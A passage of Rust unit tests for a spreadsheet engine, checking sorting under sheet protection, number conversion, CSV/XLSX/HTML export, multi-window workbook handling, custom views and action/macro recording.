    s.execute("data.sortAscending", json!({})).unwrap();

    // Locked cells: ticking Sort does not let them be reordered, as in Excel.
    let mut s = {
        let mut t = super::tests::s();
        for (c, v) in [("A1", "Head"), ("A2", "2"), ("A3", "1")] {
            t.execute("cell.set", json!({"cell": c, "input": v})).unwrap();
        }
        t
    };
    s.execute("review.protectSheet", json!({})).unwrap();
    allow(&mut s, |p| p.sort = true);
    assert!(s.execute("data.sortAscending", json!({})).is_err(), "locked cells cannot be sorted");
    assert_eq!(order(&s), (Value::Number(2.0), Value::Number(1.0)));
}

#[test]
fn convert_to_number_turns_numbers_stored_as_text_into_numbers() {
    let mut s = s();
    let value = |s: &mut Session, cell: &str| s.execute("cell.get", json!({"cell": cell})).unwrap()["value"].clone();
    for (cell, input) in [("A1", "'123"), ("A2", "'1,000.5"), ("A3", "'abc"), ("A4", "'3/4/2026"), ("A5", "=\"7\"")] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
    }
    s.execute("home.bold", json!({"range": "A1", "on": true})).unwrap();
    let r = s.execute("formulas.convertToNumber", json!({"range": "A1:A5"})).unwrap();
    assert_eq!(r["converted"], 2);
    assert_eq!(value(&mut s, "A1"), json!(123.0));
    assert_eq!(value(&mut s, "A2"), json!(1000.5));
    // Words, date text and a formula's text result stay as they are.
    assert_eq!(value(&mut s, "A3"), json!("abc"));
    assert_eq!(value(&mut s, "A4"), json!("3/4/2026"));
    assert_eq!(value(&mut s, "A5"), json!("7"));
    assert_eq!(s.execute("cell.get", json!({"cell": "A1"})).unwrap()["style"]["font"]["bold"], true, "the format is kept");
    // SUM now counts them; undo brings the text back in one step.
    s.execute("cell.set", json!({"cell": "B1", "input": "=SUM(A1:A2)"})).unwrap();
    assert_eq!(value(&mut s, "B1"), json!(1123.5));
    s.execute("edit.undo", json!({})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(value(&mut s, "A1"), json!("123"));
    // With no range it works on the selection.
    s.execute("selection.set", json!({"range": "A2"})).unwrap();
    assert_eq!(s.execute("formulas.convertToNumber", json!({})).unwrap()["converted"], 1);
    assert_eq!(value(&mut s, "A1"), json!("123"));
}

#[test]
fn saving_csv_keeps_leading_empty_columns_and_rows() {
    let wb = gridcraft_xlsx::read_csv(b",x\r\n\r\n,,y\r\n", &gridcraft_xlsx::CsvOptions::default()).unwrap();
    let out = crate::io::save_bytes(&wb, "a.csv").unwrap();
    assert_eq!(String::from_utf8(out).unwrap(), ",x,\r\n,,\r\n,,y\r\n");
}

#[test]
fn rotate_refuses_a_protected_sheet() {
    let mut s = s();
    let id = s.execute("insert.shape", json!({"kind": "rectangle"})).unwrap()["shape"].clone();
    s.execute("review.protectSheet", json!({})).unwrap();
    let r = s.execute("arrange.rotate", json!({"kind": "shape", "id": id}));
    assert!(r.unwrap_err().to_string().contains(crate::cmd::PROTECTED));
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].rotation, 0.0);
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("arrange.rotate", json!({"kind": "shape", "id": id})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].rotation, 90.0);
}

#[test]
fn rotate_rejects_flip_param_instead_of_swapping_size() {
    let mut s = s();
    let id = s.execute("insert.shape", json!({"kind": "rectangle"})).unwrap()["shape"].clone();
    let size = |s: &Session| {
        let a = &s.doc().unwrap().wb.active().unwrap().shapes[0].anchor;
        (a.width, a.height)
    };
    let (w, h) = size(&s);
    assert_ne!(w, h);
    let before = s.doc().unwrap().wb.clone();
    for flip in ["horizontal", "vertical", "sideways"] {
        let r = s.execute("arrange.rotate", json!({"kind": "shape", "id": id, "flip": flip}));
        assert!(matches!(r, Err(crate::EngineError::BadParams { .. })), "flip {flip}: {r:?}");
        assert_eq!(size(&s), (w, h));
        assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before));
    }
    s.execute("arrange.rotate", json!({"kind": "shape", "id": id})).unwrap();
    let sh = &s.doc().unwrap().wb.active().unwrap().shapes[0];
    assert_eq!(sh.rotation, 90.0, "Rotate turns the shape");
    assert_eq!((sh.anchor.width, sh.anchor.height), (w, h), "the turn is the shape's rotation, not a resize");
}

#[test]
fn box_whisker_quartile_methods_survive_xlsx() {
    use gridcraft_model::QuartileMethod;
    let mut s = s();
    chart_data(&mut s);
    s.execute("insert.chart", json!({"range": "A1:C5", "type": "boxWhisker"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().charts[0].series[0].quartiles, QuartileMethod::Exclusive);
    s.execute("chart.set", json!({"quartiles": "inclusive"})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().charts[0].series.iter().all(|s| s.quartiles == QuartileMethod::Inclusive));
    for invalid in [json!("median"), json!(null), json!(1)] {
        assert!(s.execute("chart.set", json!({"quartiles": invalid, "title": "Changed"})).is_err());
    }
    assert_ne!(s.doc().unwrap().wb.active().unwrap().charts[0].title.as_deref(), Some("Changed"));
    // Imported series can differ; changing a chart's setting applies to all its series.
    let mut wb = (*s.doc().unwrap().wb).clone();
    let sh = wb.sheet_mut(0).unwrap();
    assert!(sh.charts[0].series.len() > 1);
    sh.charts[0].series[1].quartiles = QuartileMethod::Exclusive;
    let bytes = gridcraft_xlsx::write_xlsx(&wb).unwrap();
    let (back, _) = gridcraft_xlsx::read_xlsx(&bytes).unwrap();
    let series = &back.active().unwrap().charts[0].series;
    assert_eq!(series[0].quartiles, QuartileMethod::Inclusive);
    assert_eq!(series[1].quartiles, QuartileMethod::Exclusive);
    s.execute("chart.set", json!({"quartiles": "exclusive"})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().charts[0].series.iter().all(|s| s.quartiles == QuartileMethod::Exclusive));
}

#[test]
fn journal_is_capped_by_serialized_size() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "5"})).unwrap();
    // Large entries (like a `file.open` with its base64): the oldest go once the cap is passed.
    let pad = "x".repeat(crate::JOURNAL_MAX_BYTES / 8);
    for i in 0..12 {
        s.execute("selection.set", json!({"range": "B2", "pad": pad, "n": i})).unwrap();
    }
    let bytes: usize = s.journal.iter().map(|e| serde_json::to_vec(e).unwrap().len()).sum();
    assert!(bytes <= crate::JOURNAL_MAX_BYTES, "{bytes}");
    assert!(s.journal.len() < 12, "{}", s.journal.len());
    assert_eq!(s.journal.last().unwrap().1["n"], 11, "the newest entries stay");
    // Small entries are kept as they were.
    s.execute("cell.set", json!({"cell": "A2", "input": "=SUM(A1)"})).unwrap();
    assert_eq!(s.journal.last().unwrap(), &("cell.set".to_string(), json!({"cell": "A2", "input": "=SUM(A1)"})));
}

/// The journal's cap drops the oldest entries; a recording that saw them cannot be saved as if it
/// were complete, so stopping reports the loss instead of storing a partial script.
#[test]
fn recording_that_loses_steps_to_the_journal_is_refused() {
    let mut s = s();
    s.execute("automate.recordActions", json!({})).unwrap();
    // Past the 10,000-entry cap the oldest half is dropped, and these are recorded steps: the
    // script would be missing them.
    for _ in 0..10_020 {
        s.execute("selection.set", json!({"range": "A1"})).unwrap();
    }
    let r = s.execute("automate.recordActions", json!({"stop": true, "name": "Steps"}));
    assert!(r.is_err(), "{r:?}");
    assert!(s.doc().unwrap().wb.names.iter().all(|n| n.name != "_sc_scripts"), "nothing is saved");
}

#[test]
fn html_export_draws_charts_as_inline_svg_with_their_text() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Month", "Sales"], ["Jan", 5], ["Feb", 7], ["Mar", 9]]})).unwrap();
    s.execute("insert.chart", json!({"range": "A1:B4", "type": "column", "title": "Quarterly <Sales>", "at": "D2", "width": 300, "height": 200}))
        .unwrap();
    let html = crate::io::to_html(&s.doc().unwrap().wb, 0).unwrap();
    assert!(html.contains("<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"300\" height=\"200\""), "{html}");
    assert!(html.contains(">Quarterly &lt;Sales&gt;</text>"), "the title is drawn as escaped text: {html}");
    assert!(html.contains("position:absolute;left:"), "{html}");
    assert!(html.contains("<rect "), "{html}");
}

#[test]
fn html_export_draws_pie_wedges_as_svg_paths() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Region", "Share"], ["North", 60], ["South", 40]]})).unwrap();
    s.execute("insert.chart", json!({"range": "A1:B3", "type": "pie", "title": "Share"})).unwrap();
    let html = crate::io::to_html(&s.doc().unwrap().wb, 0).unwrap();
    assert!(html.matches("<path d=\"M").count() >= 2, "one wedge per slice: {html}");
    assert!(html.contains(">North</text>") && html.contains(">South</text>"), "the legend names the slices: {html}");
}

#[test]
fn html_export_ignores_sheet_background_as_floating_picture() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Long text that must not be clipped"]]})).unwrap();
    s.execute("pageLayout.background", json!({"base64": crate::io::base64_encode(&tiny_png())})).unwrap();
    let html = crate::io::to_html(&s.doc().unwrap().wb, 0).unwrap();
    assert!(!html.contains("table-layout") && !html.contains("<img") && !html.contains("position:relative"), "{html}");
}

#[test]
fn html_export_without_pictures_or_charts_has_no_fixed_geometry() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["a", "b"]]})).unwrap();
    let html = crate::io::to_html(&s.doc().unwrap().wb, 0).unwrap();
    assert!(!html.contains("<colgroup>") && !html.contains("table-layout") && !html.contains("<svg") && !html.contains("<img"), "{html}");
}

#[test]
fn switch_windows_lists_workbooks_by_stable_id_and_switches_to_one() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "first"})).unwrap();
    let book1 = s.doc().unwrap().uid;
    s.execute("file.new", json!({})).unwrap();
    s.execute("file.new", json!({})).unwrap();
    let book3 = s.doc().unwrap().uid;
    let list = s.execute("view.switchWindows", json!({})).unwrap();
    let rows = list.as_array().unwrap();
    assert_eq!(rows.len(), 3);
    assert_eq!((rows[0]["doc"].as_u64(), rows[0]["title"].as_str(), rows[0]["dirty"].as_bool()), (Some(book1), Some("Book1"), Some(true)));
    assert_eq!((rows[2]["dirty"].as_bool(), rows[2]["active"].as_bool()), (Some(false), Some(true)));

    // Closing a workbook shifts the indexes but not the ids.
    s.execute("window.activate", json!({"index": 1})).unwrap();
    s.execute("file.close", json!({"force": true})).unwrap();
    assert_eq!(s.document_index(book3), Some(1));
    let list = s.execute("view.switchWindows", json!({"doc": book1})).unwrap();
    assert_eq!(s.doc().unwrap().uid, book1);
    assert_eq!(v(&s, "A1"), Value::text("first"));
    assert_eq!(list[0]["active"].as_bool(), Some(true));
    s.execute("file.save", json!({"path": std::env::temp_dir().join(format!("gridcraft-uid-{}.xlsx", std::process::id()))})).unwrap();
    assert_eq!(s.doc().unwrap().uid, book1, "saving keeps the id");
    let _ = std::fs::remove_file(std::env::temp_dir().join(format!("gridcraft-uid-{}.xlsx", std::process::id())));

    assert!(s.execute("view.switchWindows", json!({"doc": book3 + 1000})).is_err());
    assert!(s.execute("view.switchWindows", json!({"doc": "Book1"})).is_err());
    assert_eq!(s.doc().unwrap().uid, book1, "a bad id leaves the active workbook alone");
}

#[test]
fn new_window_shares_the_workbook_and_closes_window_by_window() {
    let mut s = s();
    let book = s.doc().unwrap().uid;
    assert_eq!(s.windows().len(), 1, "a new workbook opens in one window");
    let first = s.active_window().unwrap();
    assert_eq!(s.window_title(first).as_deref(), Some("Book1"));

    let r = s.execute("view.newWindow", json!({})).unwrap();
    let second = r["window"].as_u64().unwrap();
    assert_eq!(s.documents().len(), 1, "no copy of the workbook");
    assert_eq!((s.windows().len(), s.active_window()), (2, Some(second)));
    assert_eq!(s.window_title(first).as_deref(), Some("Book1:1"));
    assert_eq!(s.window_title(second).as_deref(), Some("Book1:2"));
    assert!(!s.doc().unwrap().is_dirty());

    // An edit in window 2 is in window 1's workbook, and saving from window 2 saves it.
    s.execute("cell.set", json!({"cell": "A1", "input": "shared"})).unwrap();
    let path = std::env::temp_dir().join(format!("gridcraft-windows-{}.xlsx", std::process::id()));
    s.execute("file.save", json!({"path": path})).unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    assert_eq!((s.doc().unwrap().uid, v(&s, "A1")), (book, Value::text("shared")));
    assert!(!s.doc().unwrap().is_dirty(), "saved from the other window");
    assert_eq!(s.doc().unwrap().path.as_deref(), path.to_str());
    let _ = std::fs::remove_file(&path);

    // Closing one window keeps the workbook and renumbers the titles; the last one closes it.
    s.execute("cell.set", json!({"cell": "A2", "input": "unsaved"})).unwrap();
    let r = s.execute("file.close", json!({})).unwrap();
    assert_eq!((r["closed"].as_bool(), r["document"].as_bool()), (Some(true), Some(false)), "no prompt for one of two windows");
    assert_eq!((s.windows().len(), s.active_window()), (1, Some(second)));
    assert_eq!(s.window_title(second).as_deref(), Some(s.doc().unwrap().display_title().as_str()));
    let r = s.execute("window.close", json!({})).unwrap();
    assert_eq!(r["closed"].as_bool(), Some(false), "the last window asks about unsaved changes");
    assert_eq!(s.documents().len(), 1);
    s.execute("window.close", json!({"force": true})).unwrap();
    assert!(s.documents().is_empty() && s.windows().is_empty() && s.active_window().is_none());
}

#[test]
fn switching_windows_swaps_their_views_without_dirtying_the_workbook() {
    let mut s = s();
    s.execute("home.insertSheet", json!({})).unwrap();
    let path = std::env::temp_dir().join(format!("gridcraft-window-views-{}.xlsx", std::process::id()));
    s.execute("file.save", json!({"path": path})).unwrap();
    let _ = std::fs::remove_file(&path);
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    s.execute("selection.set", json!({"range": "B2:C3"})).unwrap();
    let first = s.active_window().unwrap();
    let second = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    s.execute("sheet.activate", json!({"sheet": 1})).unwrap();
    s.execute("selection.set", json!({"range": "D4"})).unwrap();
    assert!(!s.doc().unwrap().is_dirty());

    s.execute("window.activate", json!({"window": first})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!((d.wb.active_sheet(), d.selection.a1()), (0, "B2:C3".to_string()));
    assert!(!d.is_dirty(), "a window's sheet and selection are not document changes");
    s.execute("view.switchWindows", json!({"window": second})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!((d.wb.active_sheet(), d.selection.a1()), (1, "D4".to_string()));
    assert!(!d.is_dirty());

    // A routed command acts in its window and leaves the active one showing.
    s.execute_in(crate::Target::Window(first), "cell.set", json!({"cell": "A1", "input": "in window 1"})).unwrap();
    assert_eq!(s.active_window(), Some(second));
    assert_eq!(s.doc().unwrap().wb.sheets[0].value(CellRef::parse("A1").unwrap()), Value::text("in window 1"));
    assert_eq!(s.doc().unwrap().selection.a1(), "D4");
}

#[test]
fn window_swaps_share_the_workbook_and_save_records_the_latest_window_sheet() {
    let mut s = s();
    s.execute("home.insertSheet", json!({})).unwrap();
    let path = std::env::temp_dir().join(format!("gridcraft-window-arc-{}.xlsx", std::process::id()));
    s.execute("file.save", json!({"path": path})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    s.execute("selection.set", json!({"range": "B2"})).unwrap();
    let first = s.active_window().unwrap();
    let second = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    s.execute("sheet.activate", json!({"sheet": 1})).unwrap();
    s.execute("selection.set", json!({"range": "C3:D4"})).unwrap();

    // Swapping windows, as the interface does before drawing each one, never copies the workbook.
    let before = s.doc().unwrap().wb.clone();
    for _ in 0..3 {
        s.show_window(first);
        assert_eq!((s.doc().unwrap().wb.active_sheet(), s.doc().unwrap().selection.a1()), (0, "B2".to_string()));
        s.activate_window(second);
        assert_eq!((s.doc().unwrap().wb.active_sheet(), s.doc().unwrap().selection.a1()), (1, "C3:D4".to_string()));
        s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
        s.execute("sheet.activate", json!({"sheet": 1})).unwrap();
    }
    let d = s.doc().unwrap();
    assert!(std::sync::Arc::ptr_eq(&before, &d.wb), "a window swap or sheet switch copied the workbook");
    assert!(!d.is_dirty());

    // A command run in window 2 edits window 2's sheet at its selection.
    s.execute("cell.set", json!({"input": "two"})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!(d.wb.sheets[1].value(CellRef::parse("C3").unwrap()), Value::text("two"));
    assert_eq!(d.wb.sheets[0].value(CellRef::parse("B2").unwrap()), Value::Empty);
    s.show_window(first);
    assert_eq!(s.doc().unwrap().wb.active_sheet(), 0);

    // The most recently active window is window 2: the file records its sheet.
    s.execute_in(crate::Target::Window(second), "file.save", json!({"path": path})).unwrap();
    let mut t = Session::new();
    t.execute("file.open", json!({"path": path})).unwrap();
    let _ = std::fs::remove_file(&path);
    assert_eq!(t.doc().unwrap().wb.active_sheet(), 1);
    s.activate_window(first);
    s.execute("file.save", json!({"path": path})).unwrap();
    let mut t = Session::new();
    t.execute("file.open", json!({"path": path})).unwrap();
    let _ = std::fs::remove_file(&path);
    assert_eq!(t.doc().unwrap().wb.active_sheet(), 0);
}

#[test]
fn arrange_all_picks_the_visible_windows_active_first() {
    let mut s = s();
    let book1 = s.active_window().unwrap();
    let book1b = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    s.execute("file.new", json!({})).unwrap();
    let book2 = s.active_window().unwrap();
    let r = s.execute("view.arrangeAll", json!({})).unwrap();
    assert_eq!(r, json!({"arrange": "tiled", "windows": [book2, book1, book1b]}));
    s.execute("window.activate", json!({"window": book1b})).unwrap();
    s.execute("view.hideWindow", json!({"window": book2})).unwrap();
    let r = s.execute("view.arrangeAll", json!({"arrange": "cascade", "activeWorkbook": true})).unwrap();
    assert_eq!(r, json!({"arrange": "cascade", "windows": [book1b, book1]}));
    assert!(s.execute("view.arrangeAll", json!({"arrange": "diagonal"})).is_err());
}

#[test]
fn hide_unhide_and_switch_by_window_id() {
    let mut s = s();
    let book1 = s.doc().unwrap().uid;
    let w1 = s.active_window().unwrap();
    let w2 = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    s.execute("file.new", json!({})).unwrap();
    let w3 = s.active_window().unwrap();
    s.execute("view.hideWindow", json!({})).unwrap();
    assert_eq!(s.active_window(), Some(w2), "the most recent visible window comes forward");
    let list = s.execute("window.list", json!({})).unwrap();
    let rows = list.as_array().unwrap();
    assert_eq!(rows.len(), 3);
    assert_eq!((rows[0]["window"].as_u64(), rows[0]["title"].as_str(), rows[0]["doc"].as_u64()), (Some(w1), Some("Book1:1"), Some(book1)));
    assert_eq!((rows[2]["title"].as_str(), rows[2]["hidden"].as_bool()), (Some("Book2"), Some(true)));
    assert_eq!(rows[1]["active"].as_bool(), Some(true));
    s.execute("view.unhideWindow", json!({})).unwrap();
    assert_eq!(s.active_window(), Some(w3));
    assert!(!s.window(w3).unwrap().hidden);
    // A workbook id goes to that workbook's most recent window.
    s.execute("view.switchWindows", json!({"doc": book1})).unwrap();
    assert_eq!(s.active_window(), Some(w2));
    assert!(s.execute("window.activate", json!({"window": 999})).is_err());
    assert_eq!(s.active_window(), Some(w2));
}

/// Record Actions refuses window/workbook actions that a script cannot replay and that would
/// leave the recording's workbook: they never enter the journal or the saved script.
#[test]
fn recording_refuses_window_and_workbook_actions() {
    let mut s = s();
    s.execute("file.new", json!({})).unwrap();
    let doc_a = s.doc().unwrap().uid;
    let w_a = s.active_window().unwrap();
    let w_b = s.windows().iter().find(|w| w.doc_uid != doc_a).unwrap().id;
    s.execute("automate.recordActions", json!({})).unwrap();
    let start = s.recording.expect("recording is active");
    for (id, params) in [
        ("window.activate", json!({"window": w_b})),
        ("window.close", json!({})),
        ("view.hideWindow", json!({})),
        ("view.switchWindows", json!({"window": w_b})),
        ("view.newWindow", json!({})),
        ("file.new", json!({})),
        ("file.close", json!({})),
    ] {
        let e = s.execute(id, params).unwrap_err().to_string();
        assert!(e.contains("Stop recording"), "{id}: {e}");
        assert_eq!(s.active_window(), Some(w_a), "{id} keeps the recording window");
        assert_eq!(s.doc().unwrap().uid, doc_a, "{id} keeps the recording workbook");
    }
    assert_eq!(s.documents().len(), 2, "no workbook was opened or closed");
    assert!(
        !s.journal
            .iter()
            .skip(start)
            .any(|(id, _)| matches!(id.as_str(), "view.hideWindow" | "window.activate" | "window.close" | "file.new" | "file.close")),
        "refused actions were not journaled: {:?}",
        &s.journal[start..]
    );
    let r = s.execute("automate.recordActions", json!({"stop": true, "name": "Clean"})).unwrap();
    assert_eq!(r["steps"], 0, "{r}");
}

/// The Selection Pane lists ordinary pictures but not the non-selectable sheet background.
#[test]
fn selection_pane_hides_the_sheet_background() {
    let mut s = s();
    let png = crate::io::base64_encode(&tiny_png());
    let background = s.execute("pageLayout.background", json!({"base64": png.clone()})).unwrap()["image"].as_u64().unwrap();
    let ordinary = s.execute("insert.picture", json!({"base64": png, "at": "C3", "alt": "ordinary"})).unwrap()["image"].as_u64().unwrap();
    let list = s.execute("arrange.selectionPane", json!({})).unwrap();
    let images: Vec<u64> = list.as_array().unwrap().iter().filter(|o| o["kind"] == "image").filter_map(|o| o["id"].as_u64()).collect();
    assert_eq!(images, vec![ordinary], "the background {background} is not a selectable object");
}

/// A saved view follows its worksheet by persistent name when movement or renaming changes its
/// index, survives saving/reopening, and refuses showing once that worksheet was deleted.
#[test]
fn custom_views_follow_the_saved_worksheet_identity() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Second"})).unwrap();
    s.execute("selection.set", json!({"range": "B2"})).unwrap();
    s.execute("view.customViews", json!({"save": "at second"})).unwrap();
    s.execute("sheet.move", json!({"sheet": 1, "to": 0})).unwrap();
    s.execute("sheet.rename", json!({"sheet": 0, "name": "Renamed"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 1})).unwrap();
    s.execute("view.customViews", json!({"show": "at second"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active_sheet(), 0, "the view follows the moved and renamed sheet");
    assert_eq!(s.doc().unwrap().selection.active, CellRef::parse("B2").unwrap());
    let bytes = crate::io::save_bytes(&s.doc().unwrap().wb, "book.xlsx").unwrap();
    let (wb, _) = gridcraft_xlsx::read_xlsx(&bytes).unwrap();
    let mut reopened = Session::new();
    reopened.add_document(crate::DocState::new(wb, None, "Book".into(), crate::Trust::FromFile));
    reopened.execute("sheet.activate", json!({"sheet": 1})).unwrap();
    reopened.execute("view.customViews", json!({"show": "at second"})).unwrap();
    assert_eq!(reopened.doc().unwrap().wb.active_sheet(), 0, "the view opens after saving and reopening");
    assert_eq!(reopened.doc().unwrap().selection.active, CellRef::parse("B2").unwrap());
    reopened.execute("home.deleteSheet", json!({"sheet": 0})).unwrap();
    reopened.execute("home.insertSheet", json!({"name": "Renamed"})).unwrap();
    let e = reopened.execute("view.customViews", json!({"show": "at second"})).unwrap_err().to_string();
    assert!(e.contains("no such view"), "deleting the sheet removes its saved view: {e}");
}

/// A same-workbook window activation records the destination sheet and selection, so replay
/// clears the same cells as the live recording.
#[test]
fn recording_window_navigation_restores_selection_context() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "keep"})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "clear"})).unwrap();
    let first = s.active_window().unwrap();
    let second = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("window.activate", json!({"window": second})).unwrap();
    s.execute("selection.set", json!({"cell": "B2"})).unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("automate.recordActions", json!({})).unwrap();
    s.execute("window.activate", json!({"window": second})).unwrap();
    s.execute("edit.clearContents", json!({})).unwrap();
    let saved = s.execute("automate.recordActions", json!({"stop": true, "name": "Clear second"})).unwrap();
    assert_eq!(saved["steps"], json!(3), "{saved}");
    // Replaying from the first window on A1 still selects B2 before clearing.
    s.execute("cell.set", json!({"cell": "B2", "input": "again"})).unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("automate.runScript", json!({"name": "Clear second"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text("keep"), "the first window's A1 is untouched");
    assert_eq!(v(&s, "B2"), Value::Empty, "the destination window's B2 was cleared on replay");
}

/// Child-window edits in another workbook are refused before execution and journaling, while a
/// targeted command on that workbook runs unrecorded and a targeted Stop saves in the recording's
/// own workbook.
#[test]
fn recording_refuses_child_workbook_edits_but_allows_targeted_operations() {
    let mut s = s();
    s.execute("file.new", json!({})).unwrap();
    let doc_a = s.doc().unwrap().uid;
    let w_a = s.active_window().unwrap();
    let w_b = s.windows().iter().find(|w| w.doc_uid != doc_a).unwrap().id;
    let doc_b = s.window(w_b).unwrap().doc_uid;
    s.execute("automate.recordActions", json!({})).unwrap();
    let start = s.recording.expect("recording active");
    // A targeted command on the other workbook still runs, but is not captured into A's script.
    s.execute_in(crate::Target::Window(w_b), "cell.set", json!({"cell": "A1", "input": "targeted"})).unwrap();
    assert_eq!(
        s.windows()
            .iter()
            .find(|w| w.id == w_b)
            .and_then(|_| s.documents().iter().find(|d| d.uid == doc_b))
            .and_then(|d| d.wb.sheet(0))
            .map(|sh| sh.value(CellRef::parse("A1").unwrap()).display()),
        Some("targeted".into())
    );
    assert!(s.journal.iter().skip(start).any(|(id, _)| id == "cell.set"), "targeted edits stay in the session journal");
    // An unguarded edit in the other workbook (as during its child-window draw) is refused.
    s.activate_window(w_b);
    let e = s.execute("cell.set", json!({"cell": "A2", "input": "blocked"})).unwrap_err().to_string();
    assert!(e.contains("Stop recording"), "{e}");
    assert_eq!(
        s.documents().iter().find(|d| d.uid == doc_b).and_then(|d| d.wb.sheet(0)).map(|sh| sh.value(CellRef::parse("A2").unwrap()).display()),
        Some(String::new()),
        "the refused edit never ran"
    );
    assert!(s.journal.iter().skip(start).any(|(id, _)| id == "cell.set"), "the targeted edit stays in the session journal for history consumers");
    s.activate_window(w_a);
    // A targeted Stop saves the script in the recording's workbook, not the target workbook.
    let r = s.execute_in(crate::Target::Window(w_b), "automate.recordActions", json!({"stop": true, "name": "Owned"})).unwrap();
    let owned = s
        .documents()
        .iter()
        .find(|d| d.uid == doc_a)
        .and_then(|d| d.wb.names.iter().find(|n| n.name == "_sc_scripts"))
        .map(|n| n.formula.clone())
        .expect("script saved in recording workbook");
    assert!(owned.contains("Owned"), "{owned}");
    assert!(!owned.contains("targeted"), "the target edit is not in A's Automate script: {owned} (steps {})", r["steps"]);
    let has_script = |uid: u64| {
        s.documents().iter().find(|d| d.uid == uid).is_some_and(|d| d.wb.names.iter().any(|n| n.name == "_sc_scripts" && n.formula.contains("Owned")))
    };
    assert!(has_script(doc_a), "the script is saved in the recording workbook");
    assert!(!has_script(doc_b), "the target workbook does not receive the script");
}

/// A targeted Stop on another workbook saves into the recording's workbook; when that save is
/// refused (a paused macro debugger locks the recording workbook), the recording is kept so Stop
/// can be retried after the run ends.
#[test]
fn targeted_stop_keeps_the_recording_when_its_save_is_refused() {
    let mut s = s();
    s.execute("file.new", json!({})).unwrap();
    let w_a = s.active_window().unwrap();
    let doc_a = s.doc().unwrap().uid;
    let w_b = s.windows().iter().find(|w| w.doc_uid != doc_a).unwrap().id;
    let m = crate::macros::parse_macro(&json!({"name": "M", "output": {"onConflict": "overwrite"}, "steps": [
        {"command": "cell.set", "params": {"cell": "A1", "input": "x"}},
        {"command": "cell.set", "params": {"cell": "A2", "input": "y"}}
    ]}))
    .unwrap();
    {
        let d = s.doc_mut().unwrap();
        let mut wb = (*d.wb).clone();
        wb.macros.push(m);
        d.wb = std::sync::Arc::new(wb);
    }
    s.execute("automate.recordActions", json!({})).unwrap();
    s.execute("cell.set", json!({"cell": "C1", "input": "recorded"})).unwrap();
    s.execute("macro.debug", json!({"name": "M"})).unwrap();
    s.execute("macro.debug", json!({"action": "step"})).unwrap();
    let e = s.execute_in(crate::Target::Window(w_b), "automate.recordActions", json!({"stop": true, "name": "Kept"})).unwrap_err().to_string();
    assert!(e.contains(crate::macros::debug::BUSY), "{e}");
    assert!(s.recording.is_some(), "the failed targeted Stop keeps the recording");
    assert_eq!(s.recording_doc(), Some(doc_a), "the recording still belongs to its workbook");
    assert_eq!(s.active_window(), Some(w_a), "the target envelope leaves the recording window active");
    let r = s.execute("macro.debug", json!({"action": "step"})).unwrap();
    assert_eq!(r["executed"], 2, "{r}");
    assert!(s.macro_debug.is_none());
    let saved = s.execute("automate.recordActions", json!({"stop": true, "name": "Kept"})).unwrap();
    assert_eq!(saved["saved"], "Kept", "{saved}");
    let formula = s.doc().unwrap().wb.names.iter().find(|n| n.name == "_sc_scripts").expect("the script is saved").formula.clone();
    assert!(formula.contains("recorded"), "the recorded edit is in the saved script: {formula}");
}

/// Macro recording on a targeted workbook still captures its edit while Record Actions on A
/// records, and the edit stays out of A's Automate script.
#[test]
fn macro_recording_ignores_automate_recording_workbook_filter() {
    let mut s = s();
    s.execute("file.new", json!({})).unwrap();
    let doc_a = s.doc().unwrap().uid;
    let w_b = s.windows().iter().find(|w| w.doc_uid != doc_a).unwrap().id;
    let doc_b = s.window(w_b).unwrap().doc_uid;
    s.execute("automate.recordActions", json!({})).unwrap();
    s.execute_in(crate::Target::Window(w_b), "macro.record", json!({"relative": false})).unwrap();
    s.execute_in(crate::Target::Window(w_b), "cell.set", json!({"cell": "A1", "input": "B only"})).unwrap();
    let r = s.execute_in(crate::Target::Window(w_b), "macro.record", json!({"stop": true, "name": "On B"})).unwrap();
    assert_eq!(r["saved"], "On B", "{r}");
    assert_eq!(
        s.documents().iter().find(|d| d.uid == doc_b).and_then(|d| d.wb.sheet(0)).map(|sh| sh.value(CellRef::parse("A1").unwrap()).display()),
        Some("B only".into())
    );
    let macros_a = s.execute("macro.list", json!({})).unwrap();
    assert!(!macros_a.to_string().contains("On B"), "B's macro is saved in B, not A: {macros_a}");
